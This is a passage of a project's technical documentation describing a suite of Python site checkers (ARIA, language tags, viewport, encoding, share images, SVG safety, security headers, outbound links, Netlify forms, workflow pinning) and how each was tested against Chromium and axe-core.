Now `app/aria_check.py` also ports axe-core's `aria-required-parent` and
`aria-required-children` rules (standard library only, run by `a11y_check` on every page and
by `python -m app.aria_check page.html` on its own):

- a role that must sit inside another does, looking up through plain elements, through
  "none"/"presentation" (and the `<li>`/`<tr>` that inherit it from their list or table),
  through a `group` where the role allows one (`treeitem`, `menuitem`, `option`), and through
  `aria-owns` pointing at the element or anything around it;
- a role that must hold items holds at least one, looking down through plain elements (and
  through a `group`/`rowgroup` the role allows), with hidden ones not counted; it holds nothing
  else a screen reader would count (anything with a role, a global ARIA attribute or focus),
  unless that thing's own role belongs there (a `caption` in a `table`); an empty one passes
  while it says `aria-busy="true"` (a script is filling it).

The two tables (`REQUIRED_CONTEXT`, 14 roles; `REQUIRED_OWNED`, 13) are cut from axe-core's
`getStandards()` into `app/aria_tables.py` by `tests/make_aria_tables.py`, like the rest.

**Checked against axe-core:** `tests/aria_tree_axe.json` holds axe-core's answers for 2,544
small trees (44 by hand, 2,500 generated from a fixed seed: lists, tabs, menus, trees, grids,
tables, groups, "none", hidden items, `aria-owns`, `aria-busy`, every element with an id),
written by `tests/make_aria_tree_axe.py`; a tree is kept only if Chromium's DOM for it, written
back out, is exactly the source (none had to be dropped). Nothing the new check passes is
refused by axe-core. **Stricter on purpose, in exactly two ways the tests pin:** an empty
container (axe-core asks a person; this fails it unless `aria-busy="true"`), and elements hidden
from screen readers (axe-core skips them; this reads them, because they're broken the moment a
script shows them). The real site has none of these roles today, so nothing on it changed; the
check is there for the next page that uses tabs or a menu. **Limits:** no screen reader was
asked; CSS from stylesheets isn't read when deciding what's hidden (only `hidden`, `inert`,
`aria-hidden`, inline `display:none`/`visibility:hidden` and closed `<details>`); roles added
by scripts aren't seen.

### Every ARIA attribute and role read against the ARIA tables (0.5.298, `aria-v1`)

Tested in software, and against axe-core 4.14.1 in Chromium 159 here; no screen reader. ARIA
attributes (`aria-label`, `aria-expanded`, ...) and `role` tell a screen reader what a thing is
and what state it's in. A screen reader only obeys ARIA it recognises: `aria-labeledby` (one
"l"), `role="buton"` or `aria-expanded="yes"` pass an HTML validator and are silently ignored.
Until 0.5.298 `a11y_check` followed a few id references and read `role="img"`/`button`/`main`,
but never asked whether an attribute or role existed. Now `app/aria_check.py` (standard library
only) reads each one against the tables axe-core uses:

    python -m app.a11y_check                  # part of the usual accessibility check
    python -m app.aria_check page.html ...    # the ARIA part on its own (exit 1 if anything is wrong)

- every `aria-*` attribute is a real one (a near miss gets "did you mean") and not deprecated
  (`aria-grabbed`, `aria-dropeffect`);
- its value fits its type: `true`/`false`, one of the listed words, a whole number at or above
  its minimum, a number, ids that exist; in lowercase, with no spaces around it; empty only
  where ARIA allows it;
- `role` is exactly one role that exists, isn't abstract (`widget`, `landmark`, ...) and isn't
  deprecated (`directory`, `doc-endnote`, ...);
- a role's required states are there (`checkbox` needs `aria-checked`, `heading` needs
  `aria-level` unless it's `<h1>`-`<h6>`; axe-core's exceptions kept: a separator nobody can
  focus, a closed combobox, a slider with `aria-valuetext`), and its prohibited ones aren't
  (`role="presentation" aria-label`);
- an element that may not be named (`<div>`, `<span>`, `<p>`, a link with no `href`, an unknown
  tag) has no `aria-label`/`aria-labelledby`;
- every attribute is one the element's role supports, using the role its HTML gives it when it
  has none (`aria-pressed` on a link fails; an element with no role takes only the global ones).
  On the owner-approved homepage these are notes: today there is one, the slide dots
  `<div class="dots" aria-label="Choose a slide">` (a `<div>` can't be named; `role="group"`
  would fix it, owner's call).

The tables are cut from axe-core 4.14.1's `getStandards()` into `app/aria_tables.py` by
`tests/make_aria_tables.py`; run it again when axe-core is updated. Shown on 0.5.296 with the
real check on a copy of the site, one edit to mine.html at a time, all 18 of these passed:
`aria-labeledby`, `aria-lable`, `aria-control`, `aria-expanded="no"`, `aria-expanded=""`,
`role="buton"`, `role="nav"`, `role="landmark"`, `role="directory"`, a `role="switch"` with no
`aria-checked`, a `role="heading"` with no `aria-level`, `aria-pressed` on a link,
`aria-current="yes"`, `aria-grabbed`, `<span aria-label>`, `aria-live="loud"`, `aria-owns` at a
missing id, and `role="presentation"` on a named `<nav>`. axe-core called 14 of them
violations and asked a person to look at the other 4.

**Checked against axe-core:** `tests/aria_axe.json` holds axe-core's answers (its seven ARIA
attribute and role rules) for 3,057 snippets (60 by hand, 3,000 generated from a fixed seed),
written by `tests/make_aria_axe.py` (needs Playwright, a browser and axe-core; the tests only
read the file). Nothing the new check passes is refused by axe-core (2,152 snippets).
**Stricter than axe-core on purpose:** capital letters in a value, a role followed by fallback
roles, `role=""`, an id list where only some ids exist, a deprecated attribute, an empty value
(axe-core asks a person), `aria-label` on a `<div>` that has text (axe-core asks a person),
attributes axe-core lets through on elements with no role, and mistakes on `aria-hidden`
elements (axe-core skips those). **Limits:** no screen reader was asked; a `<th>` is always
read as a column header and an `<aside>` always as complementary (axe-core looks closer);
content added by scripts isn't checked (required parent and child roles are, since 0.5.300:
`aria-v2`, above; `aria-valuenow` between its min and max is, since 0.5.301: `aria-v3`, above; a
table's row and column numbers against its counts are, since 0.5.302: `aria-v4`, above; spans read
the spec's way, since 0.5.303: `aria-v5`, above).

### Every page's language read as a real language tag (0.5.295, `lang-v1`)

Tested in software, and against axe-core 4.14.1 and Chromium 159 here; no screen reader. A
page's `<html lang="en">` tells a screen reader which voice and pronunciation to use (and the
browser how to hyphenate and which quotation marks to draw); `lang` on part of a page does the
same for that part. The value is a BCP 47 language tag (RFC 5646): a code from the IANA
language subtag registry, then optional script, region, variants and private use, joined with
`-`. Until 0.5.295 `a11y_check` only asked that `<html lang>` wasn't empty. Now
`app/lang_tag.py` (standard library only) reads every `lang` as a tag:

    python -m app.a11y_check                 # part of the usual accessibility check
    python -m app.lang_tag en-US en_US iw    # say what's wrong with any code (exit 1 if one is bad)

- `<html lang>` must be well-formed (ASCII letters and digits, parts of 1 to 8 joined by single
  `-`, in the order language-Script-REGION-variant; no spaces around it, no `_`) and valid
  (every part in the registry, no variant or extension letter twice);
- it must name a real language: not `und`, `mul`, `mis` or `zxx`, no private-use code (`qaa` to
  `qtz`, `x-...`, regions like `ZZ`, scripts like `Qaaa`), no deprecated code (`iw` -> `he`,
  region `BU` -> `MM`), no old whole-tag code (`i-klingon` -> `tlh`), no long extended-language
  form (`zh-yue` -> `yue`) and no `-u-`/`-t-` extension; a private-use ending (`en-x-twain`)
  is fine;
- `lang` anywhere else follows the same rules, except `zxx` ("no language", for code) is
  allowed and `lang=""` fails (it means "language unknown");
- one `<html>` tag, `xml:lang` only next to a `lang` with the same value, and no
  `<meta http-equiv="content-language">`. On the owner-approved homepage these are notes.

The registry is cut down into `app/lang_subtags.py` (registry dated 2025-08-25) by
`tests/make_lang_subtags.py` from the `language-subtag-registry` npm package; run it again when
the registry changes. Shown on 0.5.294 with the real check on a copy of the site, one edit to
mine.html at a time, all 13 of these passed: `lang="english"`, `en_US`, `en-`, `" en"`, `und`,
`x-pirate`, `zz`, `en-UK`, `iw`, `xml:lang="fr"` beside `lang="en"`, `<p lang="">`,
`<span lang="espanol">` and a `content-language` meta. axe-core flagged 6 of the 13.

**Checked against axe-core and the browser:** `tests/lang_chromium.json` holds, for 2,091 tags
(95 by hand, the rest generated from fixed seeds), axe-core's `html-lang-valid` and `valid-lang`
answers and Chromium's `Intl.getCanonicalLocales`, written by `tests/make_lang_chromium.py`
(needs Playwright, a browser and axe-core; the tests only read the file). No tag the new check
passes is refused by axe-core or by Chromium; all 342 axe-core refuses are refused here too.
**Limits:** no screen reader was asked; the registry copy is the npm package's, not fetched from
IANA this session; a variant's recommended prefix (`rozaj` goes with `sl`) and the inside of
`-u-`/`-t-` extensions aren't checked; whether the words on the page really are in the named
language isn't checked; `Content-Language` in `_headers` isn't read.

### The viewport tag read the way a phone browser reads it (0.5.294, `viewport-v1`)

Tested in software, and against Chromium 159 (phone mode) here; no real phone. The viewport tag
(`<meta name="viewport" content="...">`) says how far people may pinch-zoom a page on a phone.
Blocking zoom fails WCAG 1.4.4 "Resize text", so `a11y_check` refuses it, but until 0.5.294 it
split `content` on commas only, removed spaces (not tabs or line breaks), read numbers all or
nothing and treated only `no` and `0` as "off". Now `app/viewport_meta.py` (standard library
only) reads it the way Chromium does:

    python -m app.a11y_check             # part of the usual accessibility check, nothing new to run

- keys and values are split at spaces, tabs, line breaks, `=` and `,` (a `;` is **not** a
  separator: Chromium keeps it in the value and warns); letters are lowercased (ASCII only);
- a number is read as far as it goes (`1.0x` is 1) and a value that doesn't start with one is
  0; for scales `yes` is 1, `no` is 0, `device-width`/`device-height` are 10, a negative
  number means "not set", and everything is held to 0..10;
- `user-scalable` allows zoom only for `yes`, `device-width`, `device-height` or a number of
  size 1 or more, so `false`, `none`, `0.5` and an empty value all switch zoom off;
- a later key replaces an earlier one, and a later viewport tag replaces the whole earlier one.

The rule: exactly one viewport tag per page, zoom allowed, `maximum-scale` not set or at least
2, `minimum-scale` not set or at most 1 (a bigger one starts the page zoomed in and, at 5 or more,
pins it), and no `;` in it. On the owner-approved homepage these are notes, like every other
accessibility finding there.

Shown on 0.5.293 with the real check on a copy of the site, one edit to mine.html at a time,
9 of these 10 passed, and Chromium 159 refused to zoom every one of the 9: `;` between the
settings; `maximum-scale=1` after a line break; after a tab; `maximum-scale=1.0x`;
`maximum-scale=no`; `maximum-scale=one`; `user-scalable=false`; a second viewport tag saying
`maximum-scale=1`; `minimum-scale=5`. (The tenth, `maximum-scale = 1` with spaces, was caught.)

**Checked against the browser:** `tests/viewport_chromium.json` holds Chromium 159's top and
bottom zoom for 2,038 viewport strings (38 by hand, 2,000 generated from a fixed seed), written
by `tests/make_viewport_chromium.py` (needs Playwright and a browser; the tests only read the
file). Chromium won't zoom 761 of them: the new reader passes none of those (the old one passed
470), and refuses 21 that Chromium allows, each a `minimum-scale` between 1 and 5. **Limits:**
only Chromium was compared (no Safari or Firefox here; as far as I know iPhones have ignored
`user-scalable=no` since iOS 10, which this check doesn't count on). The answers come from asking Chromium to zoom with
a DevTools call, not from a finger on a screen.

### Every file read in the encoding a browser picks (0.5.293, `charset-v1`)

Tested in software only. A browser receives bytes and must decide which encoding turns them
into letters: a byte-order mark first, then the server's `Content-Type` charset, then a
`<meta charset>` found by a quick byte-level "prescan" of the page's **first 1024 bytes**, and
otherwise a guess (Windows-1252 in most English setups, which turns `é` into `Ã©`). Until
0.5.293 the site checks read every file as UTF-8 with bad bytes quietly replaced, and nothing
looked at the declaration. Now `app/text_encoding.py` (standard library only) checks:

    python -m app.site_check static      # part of the usual site check, nothing new to run
    python -m app.text_encoding          # the same check on its own

- every page: not UTF-16; a declaration the HTML spec's prescan finds in the first 1024 bytes
  (the whole tag inside them), saying exactly `utf-8` (a `content=` form exactly
  `text/html; charset=utf-8`), written once; no `<script charset>` naming another encoding;
- every text file the site serves (`.html .css .js .json .svg .xml .txt .md` and the like):
  strict UTF-8, the first bad bytes named by line, column and hex with what they'd be in
  Windows-1252 (the usual cause), and no `�` (U+FFFD) left from an earlier bad save; JSON
  files carry no byte-order mark;
- CSS: `@charset` only as the exact `@charset "utf-8";` at the very first byte;
- SVG and XML: an `encoding=` in the XML declaration says UTF-8;
- `_headers` and `netlify.toml`: any `Content-Type` charset says utf-8 (the server's charset
  beats a page's own `<meta>`).

Shown on 0.5.292 with the real check on a copy of the site, 14 of these 15 passed (the
fifteenth, a page saved as UTF-16, failed only by accident, with messages about a missing
footer and sitemap entry): no `<meta charset>`; `windows-1252` in it; the `<meta>` pushed past
1,024 bytes by a comment; the `<meta>` only inside a comment; an `iso-8859-1` `http-equiv`
before it; a Windows curly quote byte in a heading; `@charset "iso-8859-1"` in site.css; site.css
with its em dash saved as Windows-1252; nav.js with a Latin-1 `é`; `<script charset="iso-8859-1">`;
`_headers` giving pages `charset=iso-8859-1`; `encoding="ISO-8859-1"` in favicon.svg and
`windows-1252` in sitemap.xml; a `�` already in a page. **Limits:** the prescan and the label
table are written down from the HTML and Encoding standards, not fetched this session. Compared
with Chromium 159 here on 40 inputs, 38 agree; the 2 that differ (`<meta charset>` written twice
on one tag, and a `<meta charset>` inside a `<script>` string) are refused either way, and
Chromium also reads a `<meta>` past 1,024 bytes, which the spec and this check don't count on.
No other browser was available to compare. NUL bytes and other control characters aren't checked.

### Share pictures read whole (0.5.292, `share-image-v1`)

Tested in software only. When someone pastes a link to the site into Facebook, X, Discord or
iMessage, a robot reads the page's `og:image` (X reads `twitter:image` first) and shows that
picture. Until 0.5.292 `site_check static` read only the first 24 bytes of `og:image`, and only
when it was a PNG; it never looked at `twitter:image`, or at what the `apple-touch-icon` file
actually is. Now `app/share_image.py` (standard library only) reads each of them whole:

    python -m app.site_check static      # part of the usual site check, nothing new to run

- PNG: every part's checksum, the header first, picture data present, the end marker last, nothing
  after it, and the picture data unpacked to exactly the size the header promises (never more is
  unpacked, so a "zip bomb" stops at once); every colour type, bit depth and interlacing;
- JPEG, GIF, WebP: header, size and end marker (not decoded further);
- a card picture fails if it isn't one of those four (an SVG, a web page, a Git LFS pointer), is
  5 MB or more, is under 200 x 200 (or under 300 x 157 with `summary_large_image`), is saved under
  another kind's file name (Netlify sends the type by name), or disagrees with a stated
  `og:image:width`, `og:image:height` or `og:image:type`;
- `twitter:image` is checked like `og:image` when it names a different picture; left out, X uses
  `og:image`;
- the home-screen icon must be a readable PNG under a `.png` name; not a 180 x 180 square is a note;
- the weekly live check also reads the share-picture bytes it downloads.

Shown on 0.5.291 with the real check on a copy of the site, 9 of these 10 passed (the tiny one was
caught only on the homepage, the one page that states a width): `twitter:image` naming a missing
file, `twitter:image` on another site over http, `og:image` pointing at `og-home.svg`, the PNG cut
in half, a JPEG under the `.png` name, a 120 x 63 picture, a 6 MB picture, one damaged byte, an
SVG `apple-touch-icon`, and `og:image:type` saying JPEG. **Limits:** the size limits are the
networks' published card rules as I know them, not re-fetched this session; browsers show a PNG
whose data stops early (top rows only), so refusing one is stricter than a browser; JPEG, GIF and
WebP picture data isn't decoded; no preview robot was asked here.

### An attribute written twice on one tag (0.5.291, `attr-once-v1`)

Tested in software only. The HTML spec says a browser keeps the **first** copy of an attribute
written twice on one tag (`<a href="#gone" href="#faq">` goes to `#gone`) and drops the rest.
Python's HTML reader hands over every copy, and until 0.5.291 five of the six HTML readers in the
site checks kept the **last** one, so a page a browser reads one way was checked as another.
Now every reader builds a tag's attributes with `app/html_attrs.py` (first copy, names in any
case count as one), and `site_check static` fails any tag with a repeated attribute, naming the
page, line, tag and attribute:

    python -m app.site_check static      # part of the usual site check, nothing new to run

Shown on 0.5.290 with the real checks on a copy of the site, each of these passed CI while the
same page written with only the first copy failed: a script from another site, a missing
picture, a jump link to nothing, a canonical link to another site, a `noindex` dropped from the
thanks page, an empty page language, and a form name its `form-name` field doesn't match.
Tags written inside text-only elements (`<textarea>`, `<title>`, `<script>` ...) are text and
don't count, on any Python version. Not covered: a tag inside an SVG `<title>` (Python's reader
doesn't know SVG and recent releases read any `<title>` as text; the site has none).

### Every jump link on the site (0.5.290, `frag-links-v1`)

Tested in software only. Since `frag-links-v1` (0.5.290) `app/frag_links.py` follows every jump link
(an address ending in `#part`: the in-page menus, FAQ links, skip links, "Get Started", and links
to a part of another page such as `/contribute#join`) and the site check fails one that lands
nowhere. A browser finds the part the way the HTML spec says, and so does the check:

    python -m app.frag_links             # the same check on its own (exit 0 ok, 1 a problem)

- `#` alone, a text fragment alone (`#:~:text=...`) and `#top` in any case mean the top of the page;
- otherwise an element whose `id` is exactly the part (ids are case-sensitive; a near miss in case
  is named in the message), or an `<a name>` with it; failing that, the part percent-decoded;
- a link to another page on this site is looked up in the page Netlify serves for that path
  (`/mine#faq`, `mine.html#faq`, `/#roadmap`, `../#x` from a folder page);
- a part that's only inside a `<template>` or a `<noscript>` fails (not there when the page runs);
  one inside a `hidden` element is a note (a script has to show it first); ids inside text-only
  elements (`<textarea>`, `<title>`, `<iframe>`, `<xmp>` ...) don't count, on any Python version.

Until then the site check skipped every `#...` address and the accessibility check only followed
the skip link: removing the homepage's `id="roadmap"` (so "Get Started" went nowhere) passed CI.
Also since 0.5.290 an address no browser can read (`http://[::1/x`) or one holding `%00` is
reported against its page instead of stopping the whole site check with exit 2. Not covered:
`#part` links into GitHub files (GitHub makes those ids itself), ids a page's script adds at run
time, and pages that leave out optional end tags around a `hidden` element (ours close theirs).

### Every SVG picture the site serves (0.5.289, `svg-check-v1`)

Tested in software only. Since `svg-check-v1` (0.5.289) `app/svg_check.py` reads every `.svg` file
Netlify serves (all outside the folders `netlify.toml` hides) with Python's own XML reader, expat,
and the site check fails a file that a browser would show as nothing, run script from, or draw
with parts missing:

    python -m app.svg_check              # the same check on its own (exit 0 ok, 1 a problem)

- not well-formed XML, or a top element that isn't `<svg>` in the SVG namespace;
- no `viewBox`, a `viewBox` that isn't four numbers, or a width or height of zero or less;
- script: `<script>`, any `on...=` attribute, a `javascript:` address, a `<set>`/`<animate>` that
  changes an `href` or `on...` attribute, or HTML (`<foreignObject>`, the XHTML namespace);
- anything from outside the file: every `href` must be `#id` (an `<image>`/`<feImage>` may hold a
  `data:image/png|jpeg|gif|webp` picture), every `url()` in attributes, `style="..."` and `<style>`
  (read with `css_refs`) must be `#id`, and no `@import`, `<?xml-stylesheet?>` or `xml:base`;
- a `#id` that no element has, or one id used twice;
- a DOCTYPE with its own declarations (the reader stops there, before an entity is expanded).

Until then each of those passed CI on a copy of the real site with the logo replaced. Not
covered: SVG written inside a page (`<svg>` in HTML) beyond what `page-refs-v1` reads, `data:`
SVGs inside CSS, and whether a picture looks right (that needs eyes or a real browser).

### Every address in the site's CSS (0.5.288, `css-refs-v1`)

Tested in software only. Since `css-refs-v1` (0.5.288) `app/css_refs.py` reads CSS the way a browser
tokenizes it (CSS Syntax Level 3) and the site check uses it for linked stylesheets, the local
stylesheets they `@import`, `<style>` blocks and `style="..."` attributes. Each address is checked
against the CSP directive a browser uses for it: `font-src` inside `@font-face`, `style-src` for
`@import`, `img-src` for everything else (backgrounds, cursors, masks, `image-set()` strings), and
a local one must exist. Addresses in a stylesheet resolve against the stylesheet's own address,
inline ones against the page. CSS a browser drops without a word fails: an unquoted `url(` with a
quote, bracket or space in it, a quoted string broken across lines, a `/*` that never closes (the
rest of the file becomes a comment), and an `@import` after other rules or inside a block.

Until then each of these passed CI on a copy of the real site: a `url()` to another site or a
missing file in a `<style>` block or `style` attribute, `URL()` in capitals, an escaped `url()`,
a quoted address with a space, `image-set()` strings, an `@font-face` address with no file ending,
and whatever an `@import`ed stylesheet loads.

### Every address and setting on a page (0.5.287, `page-refs-v1`)

Tested in software only. Since `page-refs-v1` (0.5.287) `app/page_refs.py` reads the parts of each page the checker's
fixed list of `src`, `href` and `action` attributes missed. Addresses in `srcset` (split the way HTML does: a comma inside an address doesn't
split it), `imagesrcset`, `poster`, `<track src>`, `<object data>`, `<embed src>`, `formaction`,
`ping`, `<area href>`, SVG `<image href>` and `<link rel=preload|modulepreload|prefetch>` are
checked against the CSP directive a browser uses for each, and a local one must exist. A page
may not have a `<base>` (it changes where every relative address goes, and every check here
reads addresses against the page), a `<meta http-equiv="refresh">`, a `<meta http-equiv=
"Content-Security-Policy">` (enforced on top of `_headers`), or a `<meta name="referrer">` or
`referrerpolicy` attribute of `unsafe-url` or `no-referrer-when-downgrade` (each overrides
`_headers`' Referrer-Policy). Other security headers written as `<meta>` are a note: browsers
ignore them. `on...=` attributes and `javascript:` addresses count as inline script, so a CSP
without `'unsafe-inline'` in `script-src` fails them.

Until then each of these passed CI on a copy of the real site: a `<base href>`, an `<img srcset>`
on another site or naming a missing file, a `<video poster>`, `<object>`, preload link or `ping`
to another site, a `formaction` sending a form elsewhere, a meta refresh, a meta CSP, and a
meta referrer or `referrerpolicy` of `unsafe-url`.

### Security headers written once and read like a browser (0.5.284, `header-once-v1`)

Tested in software only. `static` used to check the security headers in the `/*` block of
`_headers` and nothing else in the file. Shown on 0.5.283, each of these passed CI:

- a second rule for one page, e.g. `/old-page` with `Strict-Transport-Security: max-age=0`
  (a browser that sees `max-age=0` on any one answer forgets HSTS for the whole domain);
- `Referrer-Policy` written twice under `/*`, or `strict-origin-when-cross-origin,
  unsafe-url` on one line: a browser uses the *last* policy it knows, here `unsafe-url`;
- `xmax-age=31536000; max-age=0` (the old pattern found the number inside `xmax-age`) and
  `max-age=31536000; max-age=0` (RFC 6797: a repeated directive makes browsers ignore it);
- a Content-Security-Policy with a comma, which browsers read as two policies, both enforced.

Now (`app/header_once.py`, standard library only) `static` fails when one of the six security
headers (HSTS, `X-Content-Type-Options`, `X-Frame-Options`, `Referrer-Policy`, CSP,
`Permissions-Policy`) is written under any path but `/*`, or twice in the file; HSTS is read
per RFC 6797 (directives once each, `max-age` plain digits, quoted allowed, a comma refused);
`Referrer-Policy` is judged by the last policy a browser knows; a CSP with a comma is refused;
and a `_headers` line ending at anything but a newline (U+2028, form feed ...) is refused,
since the checker and Netlify might split it differently. Other headers (`Cache-Control`,
`Link`) can still be set per path and repeated.

    python -m app.header_once            # the same check on its own

Not checked: how Netlify itself merges overlapping rules (its docs couldn't be read from this
session). The rule above doesn't depend on it: with each security header in one place, there
is nothing to merge.

### Links to other sites (0.5.215, `outbound-links-v1`)

Tested in software only. `static` (so CI, on every push) now also looks at every `<a href>`
that leaves the site, and fails when:

- it is plain `http://` (visitors would leave over an unencrypted connection);
- it opens a new tab (`target="_blank"`) without `rel="noopener"` or `"noreferrer"`;
- it points into this project's GitHub repo (`github.com/turnflockoff/boatsnhoes.meme`, any
  capitals) at `blob/main/<file>`, `raw/main/<file>` or `tree/main/<folder>` and that file or
  folder is not in the repo, e.g. a doc was moved or renamed. A link naming another branch
  is a note (it may break once that branch is deleted); other repos aren't checked.

`live --outbound` asks each other-site address once (plain GET, redirects not followed):
2xx or a redirect passes, 404/410 fails, anything else (403, 429, 5xx, no answer) is a note,
because many sites turn robots away. At most 60 addresses per run. The weekly `site-check`
workflow now runs with `--outbound`. Links a page's script builds while it runs aren't seen.

    python -m app.site_check live --url https://boatsnhoes.meme --outbound

Today's pages link to 8 other addresses, 5 of them into this repo; all pass `static`.
Not run from here against the real sites (this sandbox can't reach them); the next Monday run
of the workflow will be the first.

### Whole-answer deadline (0.5.218, `fetch-deadline-v1`)

Code audit, hundred-and-twenty-second pass. `live` talks to the live site and, with
`--outbound`, to every site the pages link to, none of which this project controls. Shown on
0.5.217 with a real server on this machine:

- urllib's `timeout` limits **each single read**, not the answer. Headers sent one byte every
  0.5 s held `fetch_url(..., timeout=2)` for 18.5 s, a dripping body for as long as it dripped.
  At the real 15 s and 2 MB cap that is hours, and the workflow had no `timeout-minutes`, so
  GitHub's 6-hour default applied.
- An answer that isn't HTTP (`HELLO`), with 101 headers, or with a 70,000-byte header line
  raised `http.client` errors that nothing caught: one odd linked site **crashed the whole run**
  with a traceback and wrote no report.
- A body that stopped before its `Content-Length` came back as a normal 200.

Now each request has `WHOLE_ANSWER_SECONDS` (30 s) from connecting to the last byte, plain or
TLS, handshake included: a timer shuts the socket from outside, which ends whatever read is
waiting (it keeps a duplicate of the socket, since the TLS wrap detaches the first one). Bad
answers are one `FetchError` line, a note for an outbound site and a failure for the site
itself; a 2xx cut short is refused; non-2xx bodies are never read (status and headers decide).
The outbound pass stops after `OUTBOUND_BUDGET_SECONDS` (600 s) and lists the addresses it
didn't ask (`not_asked` in the JSON). The workflow job stops at 30 minutes. Still standard
library only (a test checks), because the workflow installs nothing.

Tests: `tests/test_fetch_deadline.py`, 19 tests with real sockets and a TLS certificate made in
the test; 16 fail on 0.5.217 (the drip tests never return there). 15 of 15 deliberate breaks
caught. **Limits:** the name lookup (DNS) happens before the watch starts and follows the
system's own limits; nothing here was run against the real sites.

### Netlify form wiring (0.5.111, `netlify-forms-v1`)

Tested in software only; part of `static`, so CI runs it. Netlify reads each form's fields
from the HTML when the site is deployed and stores only those fields when someone sends it.
None of these mistakes shows an error on the page; each one loses what a visitor typed, so
`static` now fails on them (`app/netlify_forms.py`):

- a form that POSTs to the site without `data-netlify="true"` (nothing receives it);
- a Netlify form with no `name`, or sent with GET (the browser's default);
- a hidden `form-name` that doesn't match the form's name;
- a `netlify-honeypot` naming no field, or a `required` one;
- a field with no `name`, or two different fields with one name (checkbox and radio groups
  are fine);
- a file field without `enctype="multipart/form-data"` (only the file name arrives), or with
  `multiple` (Netlify takes one file per field);
- one form name on two pages with different fields;
- a script on a page with a Netlify form that adds a field Netlify never saw: sets `.name`,
  calls `setAttribute('name', ...)`, writes `name=` into HTML, or appends a new name to a
  `FormData`. Reading `file.name` or comparing `a.name === b` is fine.

Each good form gets a pass line, e.g. `contribute.html: form 'gpu-testers' ready for Netlify
(8 fields)`. On 2026-12-05 the fields it finds in `contribute.html` and `meme-lab.html` were
compared with the field lists Netlify itself registered for `gpu-testers` and `memes` (read
from the Netlify project, read-only): identical. Limits: the script check is a pattern
search, not a JavaScript run, so a field added some other way (a library, a template file)
isn't seen; it doesn't contact Netlify.

## Accessibility checker (`a11y-check-v1`, `bnh-a11y-check/1`)

Not part of the worker; it checks the static site's pages for common accessibility problems.

    python -m app.a11y_check                       # reads files only; CI runs it
    python -m app.a11y_check --out a11y.json --owner-page index.html

For each page (folders `netlify.toml` hides are skipped) it reads the HTML and the CSS the
page loads and checks: `<html lang>`, a title, zoom not blocked; `alt` on every image and
inline SVGs hidden or labelled; a readable name on every link and button (text inside
`aria-hidden` doesn't count); a label on every form field (a placeholder isn't one); one
`<h1>`, no skipped heading levels, one `<main>`, and a skip link into `<main>` (not a header
link) on pages with a menu; unique ids and `for`/`aria-*` references that exist; no
`tabindex` above 0; nothing focusable inside `aria-hidden`. CSS: text contrast at least
4.5:1 against the element's real background (its own, an ancestor's via a small selector
matcher with specificity and inline styles, every gradient stop; rules that match nothing
on the page, such as script-made content, are compared with the page background), focus
outline at least 3:1, no `outline: none` without a replacement, and a
`prefers-reduced-motion` rule whenever anything animates. Colours it can't read are notes.

Scripts (0.5.228, `motion-js-v1`): it also reads each page's local `<script src>` files and
inline `<script>` blocks. A script that scrolls with `behavior: 'smooth'` (or sets
`scrollBehavior = 'smooth'`) overrides the stylesheet's reduced-motion rule, so that same
statement must ask `matchMedia('(prefers-reduced-motion: reduce)').matches ? 'auto' :
'smooth'` itself; the answers written the wrong way round fail too. It reads text, one line
at a time: a check kept in a variable on another line, or a call split over lines, fails
on purpose (the one-line form always passes). Comment lines are skipped; a script that
isn't a local file is a note. Before 0.5.228 the GPU page's "Add to the form" button glided
down the page for visitors who had asked for less motion; `tests/test_motion_js.py` shows
the fix in Chromium when Playwright is installed (skipped in CI, which has no browser).

Menus (0.5.229, `menu-keys-v1`): a button with `aria-expanded` that a page script opens
(the script names the button's id, or the id its `aria-controls` points at) fails unless
some script on the page handles the `'Escape'` key; comments don't count. The subpages
share `/assets/nav.js`, which closes the menu on Escape (focus back on Menu) and when
keyboard focus leaves it, and runs the Copy buttons (`copy-buttons-v1`): "Copied ✓" only
when the text really reached the clipboard, otherwise "Not copied", the text selected on
the page and a screen-reader announcement. `tests/test_page_controls.py` (Chromium parts
skipped in CI).

Pastes (0.5.232, `paste-fit-v1`): a `<textarea>` or text, search, url or tel `<input>`
with `maxlength` fails unless some script on the page listens for `paste`
(`addEventListener('paste'`; comments don't count). A browser keeps only what fits when
someone pastes into such a field and drops the rest without a word. `/assets/nav.js`
handles it: a note under the field says "This field holds up to N characters, so the last
M you pasted were left out.", a screen reader hears it, and it goes on the next change.
The GPU page's report field instead drops its `maxlength` once its script runs
(`paste-limit-v1`), so the whole paste stays and the field's own check says how much has
to go and blocks sending. `tests/test_paste_fit.py` (Chromium parts skipped in CI).

Meme Lab captions (0.5.230, `text-fit-v1`, in `assets/meme-lab.js`, not a checker rule):
every word typed is drawn. The Text size slider sets the largest size; a caption only gets
smaller when it wouldn't fit in 90% of the width and its own 44% of the height (so top and
bottom never meet); a word too wide for a line first shrinks to 60% of the chosen size and
only then breaks. The preview's screen-reader label says what is drawn, and the status
line says once when the text had to get smaller. A slower, older "Your picture" choice can
no longer replace a newer one. `tests/test_meme_text.py` runs the page's real script under
Node with a stand-in canvas (CI runs it) and the real page in Chromium (skipped in CI).

The homepage is the owner's approved design, so its findings are **notes**, not failures
(`--owner-page`, default `index.html`). Exit 0 = no failures, 1 = something failed, 2 =
usage error. Limits: no real screen reader, no wording checks, and selectors beyond simple
classes/tags/ids/attributes and `>` fall back to the page background. A pass means "none of
these known problems", not "fully accessible". Cross-checked once with axe-core 4.10.2 in
Chromium (see BUILD-LOG 0.5.50).

## Workflow checker (`actions-pin-v1`, `bnh-workflow-check/1`)

Not part of the worker; it checks `.github/workflows/` (reads files only; CI runs it).

    python -m app.workflow_check [--workflows ../.github/workflows] [--out f.json]

Every `uses:` must be pinned to a full 40-character commit hash with the release it stands
for as a comment (`actions/checkout@<hash> # v4`), the same hash everywhere, from a reviewed
owner (`ALLOWED_OWNERS`, today only `actions`); a local `./` action or a `docker://` image
by `@sha256:` digest is fine. Each workflow needs a top-level `permissions:` with no write
access (unless listed in `WRITE_ALLOWED` with a reason), no `pull_request_target` or
`workflow_run` trigger, `persist-credentials: false` on `actions/checkout`, and no `${{ }}`
inside a `run:` script (pass values through `env:`). Exit 0 ok, 1 problems, 2 usage/no files.

To update a pinned action: push a branch that uses the tag (e.g. `@v5`) once, read the
"Download action repository 'actions/setup-python@v5' (SHA:...)" line in that CI run's log,
and pin to that hash. **Limit:** the checker can't tell whether a hash really belongs to the
release its comment names; that part is a person's (or Dependabot's) job.

## Signed worker releases, several signers (`release-sign-v1`)

Threat: someone hands a rig owner a fake or tampered copy of the worker ("download the new
miner here"), or one stolen key is enough to push a bad release. A release only counts when
at least `threshold` (minimum 2) **different** people from a pinned signer list have each
signed it with their own Ed25519 key.

